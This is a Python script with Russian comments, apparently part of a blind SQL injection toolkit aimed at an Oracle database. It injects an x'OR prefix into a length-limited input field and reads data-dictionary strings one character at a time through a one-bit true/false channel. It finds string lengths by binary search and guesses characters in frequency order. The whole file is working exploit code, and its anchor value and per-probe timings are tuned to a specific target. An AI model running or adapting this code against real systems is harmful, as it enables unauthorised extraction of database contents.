"""Чтение значений словаря Oracle через слепой канал.

Канал даёт один бит, поэтому строка читается посимвольно: на каждой позиции
опрашивается код знака, пока не совпадёт. Адрес значения должен быть коротким:
с формой якоря условие укладывается в 71 знак, без якоря — в 94, но тогда
Oracle обходит таблицу реестра целиком (2 с на пробу вместо 0,26 с).

Адрес строится через MIN() — он возвращает одно значение и потому не падает
с ORA-01427 на нескольких строках.

    python3 dict_read.py "(SELECT MIN(JOB_NAME) FROM USER_SCHEDULER_JOBS)"
"""
import os
import sys

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
from fast import truth  # noqa: E402

PREFIX = "x'OR "
SUFFIX = "--"
LIMIT = 100
ANCHOR_OVERHEAD = len("( ) AND UNP='100682474'") + len(PREFIX) + len(SUFFIX)

# Коды по частоте в PL/SQL и в именах объектов Oracle: сначала пробел и
# заглавные буквы, потом знаки и цифры, потом строчные.
CODES = ([32] + list(range(65, 91)) + list(range(48, 58)) +
         [95, 40, 41, 44, 46, 39, 58, 61, 45, 46, 59, 43, 47, 124, 37, 42] +
         list(range(97, 123)) + [13, 10, 9])


def payload_len(cond):
    return len(PREFIX + cond + SUFFIX)


def check(cond, tries=3):
    """Истина/ложь по условию; None — канал не ответил."""
    if payload_len(cond) > LIMIT:
        raise ValueError('условие не помещается в лимит поля (%d B)' % payload_len(cond))
    last = None
    for _ in range(tries):
        value = truth(cond, anchored=True)
        if value is not None:
            return value
    return None


def cond_for(addr, pos, code):
    return "ASCII(SUBSTR(%s,%d))=%d" % (addr, pos, code)


def char_at(addr, pos):
    """Знак в позиции: перебор кодов до совпадения."""
    for code in CODES:
        cond = cond_for(addr, pos, code)
        if payload_len(cond) > LIMIT:
            continue
        if check(cond):
            return chr(code)
    return None


def length(addr, upper=400):
    """Длина строки: условие «конец строки» монотонно по позиции."""
    lo, hi = 1, upper
    while lo < hi:
        mid = (lo + hi) // 2
        cond = "SUBSTR(%s,%d,1) IS NULL" % (addr, mid)
        if payload_len(cond) <= LIMIT and check(cond):
            hi = mid
        else:
            lo = mid + 1
    return lo - 1


def read(addr, maxlen=200):
    """Строка из скалярного адреса."""
    size = length(addr)
    if size > maxlen:
        size = maxlen
    return ''.join(char_at(addr, p) or '?' for p in range(1, size + 1))


def main():
    addr = sys.argv[1]
    if payload_len("ASCII(SUBSTR(%s,1))=65" % addr) + ANCHOR_OVERHEAD > LIMIT:
        print('адрес не помещается с якорем: %d B' % payload_len(addr))
    print(read(addr))


if __name__ == '__main__':
    main()
